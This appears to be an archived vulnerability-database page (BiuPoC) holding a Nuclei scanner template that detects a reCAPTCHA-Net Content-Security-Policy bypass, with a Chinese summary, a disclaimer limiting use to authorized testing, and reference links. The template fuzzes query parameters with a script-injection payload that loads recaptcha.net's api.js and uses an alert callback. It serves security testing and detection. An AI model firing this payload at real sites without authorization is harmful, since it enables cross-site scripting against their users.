---
title: 'recaptcha-net-csp-bypass: Content-Security-Policy Bypass - reCAPTCHA Net'
cve: ''
severity: 中危
type: ''
vendor: ''
product: recaptcha net
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/recaptcha-net-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/HmKg7-rIPy7JUTZ9X5rrea9H145Lg73CCE-4RW4Y-1VlEz_YoYfcUiKE20JvJXGu2ducyFDekA42X-DGNciUnMF-IG7fp_NfwScA0wgVY8H8kgrYUu-9gm8nchlT
references:
- https://s4e.io/tools/recaptcha-net-content-security-policy-bypass-scanner
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://developers.google.com/recaptcha/docs/faq
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://hackerone.com/reports/2279346
- https://stackoverflow.com/questions/39853162/recaptcha-with-content-security-policy
---

# recaptcha-net-csp-bypass: Content-Security-Policy Bypass - reCAPTCHA Net

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HmKg7-rIPy7JUTZ9X5rrea9H145Lg73CCE-4RW4Y-1VlEz_YoYfcUiKE20JvJXGu2ducyFDekA42X-DGNciUnMF-IG7fp_NfwScA0wgVY8H8kgrYUu-9gm8nchlT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：recaptcha net
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: recaptcha-net-csp-bypass

info:
  name: Content-Security-Policy Bypass - reCAPTCHA Net
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,recaptcha-net,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: recaptcha_net_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.recaptcha.net/recaptcha/api.js?onload=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "recaptcha_net_csp_xss == true"
# digest: 490a00463044022053ca6e69bd2a4c76fd21d2db43ebc4083987a9e2f1c3d80f9394cb95fc26baf902200c28b7898d43affb7823b5179cef86b7cbb03073fc127fd6d9f2708f5caeef59:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_recaptcha-net-csp-bypass-content-security-policy-bypass-recaptcha-net.yaml`](../../pocs/2025/2025_recaptcha-net-csp-bypass-content-security-policy-bypass-recaptcha-net.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/recaptcha-net-csp-bypass.yaml
- https://s4e.io/tools/recaptcha-net-content-security-policy-bypass-scanner
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://developers.google.com/recaptcha/docs/faq
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://hackerone.com/reports/2279346
- https://stackoverflow.com/questions/39853162/recaptcha-with-content-security-policy
